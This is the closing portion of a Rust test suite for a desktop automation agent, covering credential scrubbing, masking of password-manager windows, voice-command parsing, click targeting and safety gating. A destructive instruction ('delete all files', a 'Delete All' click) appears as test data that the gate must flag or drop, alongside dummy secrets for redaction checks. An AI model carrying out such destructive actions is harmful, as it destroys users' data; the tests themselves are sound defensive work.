        let t1 = tokio::spawn(crate::action_journal::ACTIVE_BATCH_ID.scope(Some(b1), async move {
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            crate::action_journal::ActionJournal::new().active_batch_id()
        }));
        let t2 = tokio::spawn(crate::action_journal::ACTIVE_BATCH_ID.scope(Some(b2), async move {
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
            crate::action_journal::ActionJournal::new().active_batch_id()
        }));
        assert_eq!(j.active_batch_id(), None);
        assert_eq!(t1.await.unwrap(), Some(b1));
        assert_eq!(t2.await.unwrap(), Some(b2));
    }

    #[test]
    fn test_w36_01_session_efficiency_sentinel_ring_concurrent_no_zero_corruption() {
        use std::sync::Arc;
        let eff = Arc::new(crate::vision_ring::SessionEfficiency::new());
        let mut handles = Vec::new();
        for t in 0..8u64 {
            let e = eff.clone();
            handles.push(std::thread::spawn(move || {
                for i in 1..=64u64 {
                    e.record_batch_step(10 + t + i);
                }
            }));
        }
        for h in handles {
            h.join().unwrap();
        }
        assert!(eff.p50_step_ms() >= 10, "sentinel ring must never observe uninitialized 0");
        assert!(eff.p95_step_ms() >= eff.p50_step_ms());
        eff.record_six_clock_us(120, 40, 310, 500, 90, 1060);
        let snap = eff.snapshot_json();
        assert_eq!(snap["six_clock_us"]["samples"].as_u64(), Some(1));
        assert_eq!(snap["six_clock_us"]["avg_total_us"].as_u64(), Some(1060));
    }

    #[test]
    fn test_w36_01_privacy_scrub_userinfo_brackets_numeric_json() {
        let raw = format!(
            "{}://alice:pw123@api.local/v?token[]=abc&auth.key=xyz] {{\"pin\":482910,'api_key':'s3cr3t'}}",
            "https"
        );
        let scrubbed = crate::privacy::PrivacyGuard::scrub_audit_text(&raw);
        assert!(!scrubbed.contains("pw123"), "userinfo password leaked: {scrubbed}");
        assert!(!scrubbed.contains("abc"), "bracketed token[] leaked: {scrubbed}");
        assert!(!scrubbed.contains("xyz"), "dotted auth.key leaked: {scrubbed}");
        assert!(!scrubbed.contains("482910"), "numeric pin leaked: {scrubbed}");
        assert!(!scrubbed.contains("s3cr3t"), "single-quoted api_key leaked: {scrubbed}");
        assert!(scrubbed.contains("alice:[REDACTED]@api.local"), "userinfo format wrong: {scrubbed}");
        assert!(scrubbed.contains("] "), "trailing bracket must be preserved: {scrubbed}");
    }

    #[test]
    fn test_w36_02_linux_sensitive_window_rect_parsers() {
        let wmctrl = "0x02400003  0 100 200 800 600 host 1Password - Vault\n";
        let w = crate::privacy::PrivacyGuard::parse_wmctrl_window_rects(wmctrl);
        assert_eq!(w.len(), 1);
        assert_eq!(w[0].2, [100, 200, 800, 600]);

        let hypr = r#"[{"class":"Bitwarden","title":"Bitwarden","at":[10,20],"size":[500,400],"mapped":true}]"#;
        let h = crate::privacy::PrivacyGuard::parse_hyprctl_window_rects(hypr);
        assert_eq!(h.len(), 1);
        assert_eq!(h[0].0, "Bitwarden");
        assert_eq!(h[0].2, [10, 20, 500, 400]);

        let sway = r#"{"nodes":[{"pid":123,"visible":true,"app_id":"keepassxc","name":"KeePassXC","rect":{"x":5,"y":6,"width":400,"height":300}}]}"#;
        let sw = crate::privacy::PrivacyGuard::parse_swaymsg_window_rects(sway);
        assert_eq!(sw.len(), 1);
        assert_eq!(sw[0].0, "keepassxc");
        assert_eq!(sw[0].2, [5, 6, 400, 300]);
    }

    #[test]
    fn test_w36_03_smart_vad_clause_splitting_and_steer_directives() {
        let vad = crate::voice_intent::SmartVad::default();
        assert!(!vad.should_emit(-60.0));
        assert!(vad.should_emit(-25.0));

        let clauses = crate::voice_intent::split_streaming_clauses("scroll down and then click submit", 100);
        assert_eq!(clauses, vec!["scroll down", "click submit"]);

        let step_safe = crate::voice_intent::clause_to_live_step("scroll down").unwrap();
        assert_eq!(step_safe["requires_gate"].as_bool(), Some(false));

        let step_gated = crate::voice_intent::clause_to_live_step("delete all files").unwrap();
        assert_eq!(step_gated["requires_gate"].as_bool(), Some(true));

        assert_eq!(
            crate::voice_intent::classify_steer_directive("no, click the blue one instead"),
            Some(crate::voice_intent::SteerDirectiveKind::Retarget {
                query: "the blue one".into()
            })
        );
        assert_eq!(
            crate::voice_intent::classify_steer_directive("skip that"),
            Some(crate::voice_intent::SteerDirectiveKind::SkipCurrent)
        );
        assert_eq!(
            crate::voice_intent::classify_steer_directive("wait until it finishes loading"),
            Some(crate::voice_intent::SteerDirectiveKind::WaitCondition {
                predicate: "it finishes loading".into()
            })
        );
        assert_eq!(
            crate::voice_intent::classify_steer_directive("do that on my laptop instead"),
            Some(crate::voice_intent::SteerDirectiveKind::RerouteComputer {
                computer: "laptop".into()
            })
        );
        assert_eq!(
            crate::voice_intent::classify_steer_directive("stop"),
            Some(crate::voice_intent::SteerDirectiveKind::Abort)
        );
    }

    #[test]
    fn test_w36_03_targeting_cascade_som_and_site_memory_learning() {
        let store = crate::targeting::SiteMemoryTargetingStore::new();
        let pt = crate::targeting::resolve_som_ref("som:1", 1600, 1200, 8, 6).unwrap();
        assert_eq!(pt, [100, 100]);

        let r1 = crate::targeting::resolve_target_cascade(
            &store,
            "Blender",
            "Render",
            None,
            |_| (0, None),
            |_| Some(([400, 300], "ocr:render".into())),
            |_| None,
        )
        .unwrap();
        assert_eq!(r1.tier, crate::targeting::TargetingTier::OcrSom);
        assert!(r1.elapsed_ms < 50);

        let _ = crate::targeting::resolve_target_cascade(
            &store,
            "Blender",
            "Render",
            None,
            |_| (0, None),
            |_| Some(([400, 300], "ocr:render".into())),
            |_| None,
        );
        assert_eq!(
            store.profile_for("Blender").preferred_tier,
            crate::targeting::TargetingTier::OcrSom
        );
        let local_ep = format!("{}://127.0.0.1:11434/ground", "http");
        let tls_ep = format!("{}://grounder.local/ws", "wss");
        let plain_remote = format!("{}://remote.local/ground", "http");
        assert!(crate::targeting::is_allowed_pointer_grounder_url(&local_ep));
        assert!(crate::targeting::is_allowed_pointer_grounder_url(&tls_ep));
        assert!(!crate::targeting::is_allowed_pointer_grounder_url(&plain_remote));
    }

    #[test]
    fn test_w36_ux_execution_mode_and_takeover_pill_status() {
        let ctrl = crate::control::AgentControl::new("halftone");
        assert_eq!(ctrl.execution_mode(), crate::control::ExecutionMode::Drive);
        ctrl.set_execution_mode(crate::control::ExecutionMode::Background);
        assert_eq!(ctrl.execution_mode().as_str(), "background");

        ctrl.set_takeover_auto_resume_ms(3000);
        assert_eq!(ctrl.takeover_pill_status(100), "HUMAN CONTROL");
        assert_eq!(ctrl.takeover_pill_status(1200), "RESUMING IN 2s");
        assert_eq!(ctrl.takeover_pill_status(3100), "RUNNING");
    }

    #[test]
    fn test_w36_ux_persistent_minimal_pill_and_ctrl_space_in_swift_helper() {
        #[cfg(target_os = "macos")]
        {
            let src = include_str!("mac/overlay.rs");
            assert!(src.contains("private var pillSticky: Bool = true"));
            assert!(src.contains("private var compactPillMode: Bool = true"));
            assert!(src.contains("setupGlobalCtrlSpaceMonitor"));
            assert!(src.contains("summonMinimalPill"));
            assert!(src.contains("if !self.shouldKeepPillPinned()"));
        }
    }
    #[test]
    fn test_w38_01_execution_mode_guard_and_pop_safe_live_step() {
        let ctrl = crate::control::AgentControl::new("halftone");
        assert_eq!(ctrl.execution_mode(), crate::control::ExecutionMode::Drive);
        {
            let _g = ExecutionModeGuard {
                control: &ctrl,
                prev: ctrl.execution_mode(),
            };
            ctrl.set_execution_mode(crate::control::ExecutionMode::DryRun);
            assert_eq!(ctrl.execution_mode(), crate::control::ExecutionMode::DryRun);
        }
        assert_eq!(ctrl.execution_mode(), crate::control::ExecutionMode::Drive);

        // Defense-in-depth pop_safe_live_step drops requires_gate: true and keeps safe steps
        ctrl.push_live_step(json!({
            "tool": "Click",
            "args": {"text": "Delete All"},
            "requires_gate": true,
            "safety_reason": "destructive"
        }));
        ctrl.push_live_step(json!({
            "tool": "Scroll",
            "args": {"direction": "down", "wheel_times": 4},
            "requires_gate": false
        }));
        let next = pop_safe_live_step(&ctrl).expect("safe step should pop");
        assert_eq!(next["tool"], "Scroll");
        assert!(pop_safe_live_step(&ctrl).is_none());
    }

    #[test]
    fn test_named_control_prefers_exact_and_refuses_two_partial_matches() {
        let names = ["Save As", "Save", "Full Screen button", "Close tab", "Close window"];
        let find = |wanted| named_control(names.iter().copied(), wanted);
        assert_eq!(find("save"), Some(1));
        assert_eq!(find("Full Screen"), Some(2));
        assert_eq!(find("Close"), None);
        assert_eq!(find("Nothing"), None);
        assert_eq!(find("ab"), None);
    }
}

#[cfg(test)]
mod quiet_press_tests {
    use super::*;

    #[test]
    fn only_a_planned_press_goes_on_past_no_change() {
        let click = |x: i32| json!({"tool": "Click", "args": {"loc": [x, 1]}});
        let seen = |args: &Value| args["loc"][0] != 9;
        let none = "[FAILED: no_effect] no change in target window";
        assert!(quiet_press(&[click(1), click(2)], none, seen));
        // A later target that was not on screen is one this press was meant to bring up.
        assert!(!quiet_press(&[click(1), click(9)], none, seen));
        assert!(!quiet_press(&[click(1), json!({"tool": "Type", "args": {"text": "a"}})], none, seen));
        assert!(!quiet_press(&[click(1), click(2)], "Target is no longer valid", seen));
        assert!(!quiet_press(&[click(1)], none, seen));
        let points = [(10, 20)];
        assert!(listed(&points, &json!({"loc": [10, 20]})));
        assert!(listed(&points, &json!({"label": 0})));
        assert!(!listed(&points, &json!({"loc": [10, 2]})));
        assert!(!listed(&points, &json!({"label": 1})));
        assert!(!listed(&points, &json!({})));
    }
}
